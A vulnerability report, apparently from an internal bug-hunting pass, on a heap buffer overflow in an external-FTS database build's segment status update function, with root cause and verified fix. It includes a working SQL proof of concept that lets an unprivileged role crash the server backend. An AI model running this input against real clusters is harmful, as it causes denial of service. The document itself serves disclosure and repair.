# External FTS segment status update buffer overflow

Status: **confirmed ordinary-role SQL-reachable SIGSEGV on an external-FTS
build; fixed and runtime-verified.** This is one new core finding for the
`sql-segfault-search-next-30` pass.

## Reachability and reproduction

`gp_update_segment_configuration_mode_status(integer, "char", "char")`
(OID 7077) has default `PUBLIC EXECUTE`. In builds using external FTS,
`gp_update_segment_configuration_mode_status()` calls
`updateSegmentModeStatus()` without a superuser check. The adjacent
`gp_rewrite_segments_info(text)` (OID 7093) is also `PUBLIC EXECUTE` and can
write a same-count segment configuration to etcd. The ordinary role
`segprobe` had execute privilege on both functions.

On an external-FTS test cluster whose etcd FTS key initially contains four
segment rows, run the following as `segprobe`:

```sql
SELECT pg_catalog.gp_rewrite_segments_info(
  (SELECT string_agg(
     i::text || ' ' || (i - 1)::text || ' p p s u ' || (40000 + i)::text || ' ' ||
     repeat('H', 63) || ' ' || repeat('A', 63) || ' ' || repeat('D', 4095),
     E'\n' ORDER BY i)
   FROM generate_series(1, 4) AS s(i)));

SELECT pg_catalog.gp_update_segment_configuration_mode_status(1, 'n', 'd');
```

The first call writes four maximum-length configuration rows (16,967 bytes)
to the etcd FTS key. On the vulnerable build, the second statement terminated
the backend with SIGSEGV. The postmaster logged:

```text
PANIC XX000: Unexpected internal error: Segment process received signal SIGSEGV
1    0x5605e3589470 postgres gp_backtrace + 0x50
2    0x5605e3589745 postgres StandardHandlerForSigillSigsegvSigbus_OnMainThread + 0x175
3    0x7f767d542330 libc.so.6 <symbol not found> + 0x7d542330
4    0x5605e35bb671 postgres AllocSetFree + 0x141
5    0x5605e3655f1e postgres cleanGpSegConfigs + 0x3e
6    0x5605e3657400 postgres updateSegmentModeStatus + 0x140
7    0x5605e35fdb28 postgres gp_update_segment_configuration_mode_status + 0x68
8    0x5605e311a95e postgres <symbol not found> + 0xe311a95e
9    0x5605e31695c3 postgres <symbol not found> + 0xe31695c3
10   0x5605e312a572 postgres <symbol not found> + 0xe312a572
11   0x5605e311f52a postgres <symbol not found> + 0xe311f52a
12   0x5605e311fe94 postgres standard_ExecutorRun + 0x254
13   0x5605e3120625 postgres ExecutorRun + 0xf5
14   0x5605e33e8d2a postgres <symbol not found> + 0xe33e8d2a
15   0x5605e33eaf4a postgres PortalRun + 0x29a
16   0x5605e33e34b0 postgres exec_simple_query + 0x730
17   0x5605e33e8372 postgres PostgresMain + 0x2402
18   0x5605e331e31b postgres <symbol not found> + 0xe331e31b
19   0x5605e331f39f postgres PostmasterMain + 0xfbf
20   0x5605e2e664e8 postgres main + 0x5d8
21   0x7f767d5271ca libc.so.6 <symbol not found> + 0x7d5271ca
22   0x7f767d52728b libc.so.6 __libc_start_main + 0x8b
23   0x5605e2e6b8c5 postgres _start + 0x25

server process (PID 1535560) was terminated by signal 11: Segmentation fault
Failed process was running: SELECT pg_catalog.gp_update_segment_configuration_mode_status(1, 'n', 'd');
```

The crash was reproduced in utility mode against a local etcd v3 mock holding
the four-row FTS value. The SQL calls ran as `segprobe`, a non-superuser role.
The full postmaster CSV log was captured in the isolated test lab.

## Root cause and fix

`updateSegmentModeStatus()` allocated
`SEGMENT_CONFIGURATION_ONE_LINE_LENGTH * (total_dbs - 1)` bytes, then called
`dumpSegConfigInfo()` for all `total_dbs` rows. Unlike the removal and standby
activation paths, this function skips no row. With four 4,241-byte serialized
input rows, `dumpSegConfigInfo()` wrote four 4,242-byte output lines including
newlines. On this Linux build, the three-line allocation was 12,768 bytes and
the output was 16,968 bytes. The later free of the parsed configuration array
crashed in `AllocSetFree()`.

The fix allocates `SEGMENT_CONFIGURATION_ONE_LINE_LENGTH * (total_dbs + 1)`,
matching the capacity used by the adjacent full-configuration rewrite path.
The repeated four-row SQL case then returned `1`, and a following `SELECT 42`
also succeeded when connected directly as `segprobe`.

`make -C src/backend` passed for the external-FTS build after the fix. That
isolated build needed a temporary compile-only guard around the unrelated
`checkGpSegConfigFtsFiles()` call in `check_hot_dr()`; no such workaround was
applied to the source worktree.
